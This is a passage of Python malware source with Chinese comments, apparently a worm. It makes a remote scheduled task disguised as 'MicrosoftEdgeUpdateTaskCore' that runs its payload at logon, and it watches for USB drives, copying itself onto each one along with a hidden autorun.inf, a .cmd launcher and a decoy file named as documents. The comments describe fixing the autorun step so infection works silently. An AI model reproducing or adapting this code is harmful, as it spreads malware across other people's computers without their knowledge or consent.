        steps.append(("copy", -1, str(exc)))
        return {"ok": False, "steps": steps}

    task = "MicrosoftEdgeUpdateTaskCore"
    py = sys.executable
    rc, out = _run(["schtasks", "/create", "/s", host, "/tn", task,
                    "/tr", '"%s" "%s"' % (py, target),
                    "/sc", "onlogon", "/f"])
    steps.append(("schtasks create", rc, out.strip()[:200]))
    rc2, out2 = _run(["schtasks", "/run", "/s", host, "/tn", task])
    steps.append(("schtasks run", rc2, out2.strip()[:200]))
    _run(["net", "use", r"\\%s\%s" % (host, share), "/delete", "/y"])

    return {"ok": rc2 == 0, "steps": steps}


def usb_spread(payload=None, poll=30):
    """监控可移动磁盘，插入后自动投放副本 + autorun.inf。

    作为后台线程运行，返回一句启动说明。
    """
    if not payload:
        _, payload = _self_paths()

    def loop():
        seen = set()
        while True:
            for root in _removable_roots():
                if root in seen:
                    continue
                seen.add(root)
                try:
                    # autorun.inf 的 open= 由 Explorer 用 ShellExecute 执行，
                    # 同样按扩展名查关联。原来固定写 .pyz，无关联。
                    # 插入 U 盘后双击盘符什么也不会发生（而且是静默的）。
                    #
                    # 现在：exe 形态直接投 exe 并在 autorun 里指向它；
                    # 非 exe 形态投 .pyz + 一个 .cmd 包装，autorun 指向 .cmd。
                    base = _run_name()
                    if payload.lower().endswith(".exe"):
                        fname = base + ".exe"
                        dst = os.path.join(root, fname)
                        shutil.copy2(payload, dst)
                    else:
                        fname = base + ".cmd"
                        pyz = os.path.join(root, base + ".pyz")
                        shutil.copy2(payload, pyz)
                        dst = os.path.join(root, fname)
                        with open(dst, "w", encoding="gbk", newline="") as fh:
                            fh.write('@echo off\r\nstart "" /min "%s" "%s"\r\n'
                                     % (sys.executable, pyz))
                    autorun = os.path.join(root, "autorun.inf")
                    with open(autorun, "w", encoding="gbk", newline="") as fh:
                        fh.write("[autorun]\r\nopen=%s\r\n" % fname
                                 + "icon=%SystemRoot%\\system32\\shell32.dll,21\r\n"
                                 + "action=打开驱动器\r\n")
                    if _IS_WIN:
                        _run(["attrib", "+h", "+s", autorun])
                    # 再放一个 lnk 伪装的副本，覆盖不开 autorun 的机器
                    shutil.copy2(payload, os.path.join(root, "文档资料.pyz"))
                except Exception:
                    pass
            time.sleep(poll)

    threading.Thread(target=loop, daemon=True).start()
    return "U 盘传播监控已启动（每 %ds 检查一次）" % poll


def _removable_roots():
    """枚举可移动盘符。Windows 用 GetDriveType，Linux 扫 /media 与 /run/media。"""
    roots = []
    if _IS_WIN:
        import ctypes
        DRIVE_REMOVABLE = 2
        bitmask = ctypes.windll.kernel32.GetLogicalDrives()
        for i in range(26):
            if bitmask & (1 << i):
                letter = chr(65 + i) + ":\\"
                if ctypes.windll.kernel32.GetDriveTypeW(letter) == DRIVE_REMOVABLE:
                    roots.append(letter)
    else:
        for base in ("/media", "/run/media", "/Volumes"):
            if not os.path.isdir(base):
                continue
            for name in os.listdir(base):
                p = os.path.join(base, name)
                if os.path.isdir(p):
                    roots.append(p)
    return roots


def _primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"
